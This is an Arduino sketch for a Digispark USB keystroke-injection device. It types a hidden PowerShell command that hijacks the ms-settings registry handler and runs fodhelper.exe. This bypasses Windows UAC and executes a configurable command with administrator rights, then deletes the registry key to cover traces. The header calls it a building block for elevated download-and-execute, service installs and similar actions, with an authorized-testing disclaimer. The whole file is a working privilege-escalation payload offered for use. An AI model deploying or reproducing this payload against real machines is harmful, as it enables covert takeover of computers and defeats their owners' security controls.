/*
 * uac_bypass.ino — elevated CMD via fodhelper registry hijack
 *
 * Config: set CMD_TO_RUN below — this is the command that will execute
 * with administrator privileges.
 *
 * Chain:
 *   1. Win+R → hidden PS
 *   2. Write ms-settings Open command handler to HKCU (no UAC prompt)
 *   3. Spawn fodhelper.exe — Windows auto-elevates it and runs CMD_TO_RUN
 *   4. Clean registry key
 *
 * This payload is a building block: set CMD_TO_RUN to whatever you need
 * to run elevated (download+exec, reg edit, service install, etc.)
 *
 * Board: Digispark (Default - 16.5mhz)   Library: DigiKeyboard.h
 * FOR AUTHORIZED TESTING AND CTF ENVIRONMENTS ONLY.
 */

#include "DigiKeyboard.h"
#include "common.h"

/* Command to run with elevated privileges */
#define CMD_TO_RUN "cmd.exe /c whoami > C:\\\\Windows\\\\Temp\\\\elevated.txt"

void setup(void) { pinMode(LED, OUTPUT); DigiKeyboard.sendKeyStroke(0); }

void loop(void) {
    blink(1, 400);

    DigiKeyboard.sendKeyStroke(0);
    DigiKeyboard.sendKeyStroke(KEY_R, MOD_GUI_LEFT);
    DigiKeyboard.delay(800);

    DigiKeyboard.print("powershell -WindowStyle Hidden -NonInteractive -Command \"");
    DigiKeyboard.print(
        "$c='HKCU:\\Software\\Classes\\ms-settings\\Shell\\Open\\command';"
        "New-Item $c -Force|Out-Null;"
        "New-ItemProperty -Path $c -Name DelegateExecute -Value '' -Force|Out-Null;"
        "Set-ItemProperty -Path $c -Name '(default)' -Value '" CMD_TO_RUN "' -Force;"
        "Start-Process fodhelper.exe -WindowStyle Hidden;"
        "Start-Sleep 3;"
        "Remove-Item 'HKCU:\\Software\\Classes\\ms-settings' -Recurse -Force\""
    );
    DigiKeyboard.sendKeyStroke(KEY_ENTER);
    DigiKeyboard.delay(5000);

    blink(3, 150);
    for (;;) {}
}
